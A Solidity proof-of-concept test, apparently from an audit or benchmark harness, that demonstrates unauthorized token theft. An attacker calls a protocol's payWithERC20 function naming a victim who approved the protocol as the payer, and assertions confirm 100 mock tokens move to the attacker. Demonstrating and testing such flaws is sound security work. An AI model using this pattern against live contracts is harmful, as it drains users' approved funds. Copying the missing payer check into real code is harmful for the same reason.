// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L10_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);
    address internal constant ATTACKER = address(0xB0B);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal setup: victim holds tokens and approves the protocol.
        mockToken.mint(VICTIM, 1000 ether);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Edge probes: zero amount and zero fromAddress must revert.
        vm.prank(ATTACKER);
        (bool okZeroAmount,) = address(blueprint).call(
            abi.encodeWithSignature(
                "payWithERC20(address,uint256,address,address)",
                address(mockToken),
                0,
                VICTIM,
                ATTACKER
            )
        );
        assertFalse(okZeroAmount, "zero amount should revert");

        vm.prank(ATTACKER);
        (bool okZeroFrom,) = address(blueprint).call(
            abi.encodeWithSignature(
                "payWithERC20(address,uint256,address,address)",
                address(mockToken),
                1 ether,
                address(0),
                ATTACKER
            )
        );
        assertFalse(okZeroFrom, "zero fromAddress should revert");

        // Unauthorized transfer from victim to attacker.
        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 100 ether, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), 100 ether, "attacker did not gain");
        assertEq(mockToken.balanceOf(VICTIM), victimBefore - 100 ether, "victim did not lose");
    }
}
